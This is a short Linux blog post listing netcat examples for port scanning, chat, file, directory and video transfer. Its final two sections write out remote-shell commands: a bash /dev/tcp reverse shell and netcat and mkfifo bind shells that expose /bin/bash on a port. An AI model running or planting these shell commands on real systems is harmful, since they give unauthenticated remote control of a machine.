---
title: "Linux netcat examples"
description: "整理 netcat 常见用法示例，包括端口扫描、简易聊天服务器、文件传输等场景，帮助你把 nc 用作网络排障与测试利器。"
url: "https://feisky.xyz/posts/2015-02-12-linux-netcat-examples/"
author: "Pengfei Ni"
date: 2015-02-12T00:00:00+00:00
lastmod: 2026-11-18T10:03:49+08:00
tags: ["Linux"]
license: "CC BY-SA 4.0"
---

# Linux netcat examples

### 端口扫描

nc -z -v -n 172.31.100.7 21-25

### Chat Server

Server: nc -l 1567

Client: nc 172.31.100.7 1567

### 文件传输

Server to Client: 

Server: nc -l 1567 < file.txt 

Client: nc -n 172.31.100.7 1567 > file.txt

Client to Server:

Server: nc -l 1567 > file.txt

Client: nc 172.31.100.23 1567 < file.txt

### 目录传输

Server: tar -cvf - dir_name | nc -l 1567

Client: nc -n 172.31.100.7 1567 | tar -xvf -

### 视频播放

Server: cat video.avi | nc -l 1567

Client: nc 172.31.100.7 1567 | mplayer -vo x11 -cache 3000 -

### Reverse Shell

nc -l -p 8080 -vvv

bash -i >& /dev/tcp/10.0.0.1/8080 0>&1

### Shell

nc -l 1567 -e /bin/bash -i

mkfifo /tmp/tmp\_fifo && cat /tmp/tmp\_fifo | /bin/sh -i 2>&1 | nc -l 1567 > /tmp/tmp\_fifo
